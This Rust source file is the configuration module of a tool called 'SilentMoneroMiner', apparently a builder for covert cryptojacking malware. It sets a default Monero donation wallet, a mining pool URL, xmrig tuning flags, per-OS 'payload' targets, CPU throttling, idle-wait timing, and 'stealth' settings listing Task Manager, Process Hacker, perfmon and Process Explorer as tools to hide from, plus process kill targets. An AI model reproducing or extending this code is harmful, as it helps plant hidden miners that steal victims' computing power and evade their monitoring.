//! Configuration for SilentMoneroMiner.

use serde::{Deserialize, Serialize};

/// Default donation wallet (developer donation = 1% of hashrate).
pub const DEFAULT_WALLET: &str = "88vSE7fSMuWiVrxjquYN842pKV1gUfxMGFpsmfnfWtsZJFEUWxDhz3SghAMpuhUowpPJYEVsVV1oZB1uEDAtcHusTfAgrfy";

/// Target platforms the miner payload can be downloaded for.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum TargetOs {
    Windows,
    MacOs,
    Linux,
}

impl TargetOs {
    pub fn as_str(&self) -> &'static str {
        match self {
            TargetOs::Windows => "windows",
            TargetOs::MacOs => "macos",
            TargetOs::Linux => "linux",
        }
    }
}

impl Default for TargetOs {
    fn default() -> Self {
        TargetOs::Windows
    }
}

/// Miner configuration.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Config {
    pub pool_url: String,
    pub username: String,
    pub password: String,
    /// Developer donation wallet (1% of hashrate).
    pub wallet: String,
    /// Developer donation percent (e.g. 1.0 = 1%).
    pub donate_percent: f64,
    /// Extra xmrig command line parameters (e.g. " --asm=auto --cpu-memory-pool=1 ...").
    pub advanced_params: String,
    /// --cpu-max-threads-hint value (e.g. "75"); empty disables.
    pub cpu_max_threads_hint: String,
    pub target_os: TargetOs,
    /// Directory where the payload binary is stored.
    pub payload_dir: String,
    pub stealth_enabled: bool,
    pub stealth_targets: Vec<String>,
    pub kill_targets: Vec<String>,
    pub idle_wait_minutes: String,
    pub nicehash: bool,
    pub no_cpu: bool,
    pub tls: bool,
}

impl Default for Config {
    fn default() -> Self {
        Config {
            pool_url: "stratum+tcp://auto.c3pool.org:19999".to_string(),
            username: String::new(),
            password: String::new(),
            wallet: DEFAULT_WALLET.to_string(),
            donate_percent: 1.0,
            advanced_params: " --asm=auto --cpu-memory-pool=1 --randomx-mode=auto --randomx-no-rdmsr --cuda-bfactor-hint=12 --cuda-sleep-hint=100".to_string(),
            cpu_max_threads_hint: "75".to_string(),
            target_os: TargetOs::Windows,
            payload_dir: ".".to_string(),
            stealth_enabled: false,
            stealth_targets: Config::parse_csv(
                "Taskmgr.exe,ProcessHacker.exe,perfmon.exe,procexp.exe,procexp64.exe",
            ),
            kill_targets: Vec::new(),
            idle_wait_minutes: "5".to_string(),
            nicehash: false,
            no_cpu: false,
            tls: false,
        }
    }
}

impl Config {
    /// Parse a comma separated list of process names.
    pub fn parse_csv(input: &str) -> Vec<String> {
        input
            .split(',')
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .collect()
    }
}
